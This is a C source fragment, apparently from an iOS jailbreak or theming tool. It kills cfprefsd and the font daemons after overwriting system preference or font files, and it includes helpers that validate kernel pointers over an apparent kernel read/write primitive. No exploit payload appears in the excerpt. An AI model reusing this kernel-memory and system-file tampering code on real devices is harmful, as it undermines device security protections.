    if (sysctl(mib, 3, NULL, &size, NULL, 0) != 0 || size == 0) return;
    struct kinfo_proc *procs = malloc(size);
    if (!procs) return;
    if (sysctl(mib, 3, procs, &size, NULL, 0) != 0) {
        free(procs);
        return;
    }
    int count = (int)(size / sizeof(struct kinfo_proc));
    int killed = 0;
    for (int i = 0; i < count; i++) {
        char pname[64] = {0};
        proc_name(procs[i].kp_proc.p_pid, pname, sizeof(pname));
        if (strcasecmp(pname, "cfprefsd") == 0) {
            if (kill(procs[i].kp_proc.p_pid, SIGKILL) == 0) killed++;
        }
    }
    free(procs);
    printf("[LiquidGlass] cfprefsd cache reset killed=%d\n", killed);
    fflush(stdout);
    usleep(150000);
}

// Ask the system font daemons to reload font files after a font overwrite or
// restore.  Best-effort: only processes present in the kernel process list are
// signalled; a missing daemon is not an error.
void lara_flush_font_caches(void) {
    int mib[3] = { CTL_KERN, KERN_PROC, KERN_PROC_ALL };
    size_t size = 0;
    if (sysctl(mib, 3, NULL, &size, NULL, 0) != 0 || size == 0) return;
    struct kinfo_proc *procs = malloc(size);
    if (!procs) return;
    if (sysctl(mib, 3, procs, &size, NULL, 0) != 0) {
        free(procs);
        return;
    }
    int count = (int)(size / sizeof(struct kinfo_proc));
    int killed = 0;
    for (int i = 0; i < count; i++) {
        char pname[64] = {0};
        proc_name(procs[i].kp_proc.p_pid, pname, sizeof(pname));
        if (strcasecmp(pname, "fontd") == 0 ||
            strcasecmp(pname, "fontservicesd") == 0 ||
            strcasecmp(pname, "fontd2") == 0) {
            if (kill(procs[i].kp_proc.p_pid, SIGKILL) == 0) killed++;
        }
    }
    free(procs);
    printf("[Fonts] font cache reset killed=%d\n", killed);
    fflush(stdout);
    usleep(100000);
}

bool ds_is_mapped(uint64_t address) {
    return krw_is_mapped(address) != 0;
}

bool ds_isvalid(uint64_t value) {
    if (!value) {
        return false;
    }
    if (lara_profile_is_kptr(value)) {
        return true;
    }
    uint64_t p = lara_profile_preserve_ptr(value);
    if (p && lara_profile_is_kptr(p)) {
        return true;
    }
    uint64_t c = lara_profile_normalize_ptr(value);
    uint16_t top_bits = (c >> 48) & 0xFFFF;
    if (top_bits == 0xFFFE && !lara_profile_is_wide_va()) {
        return true;
    }
    return false;
}

bool ds_supports_kcall(void) {
    return false;
}
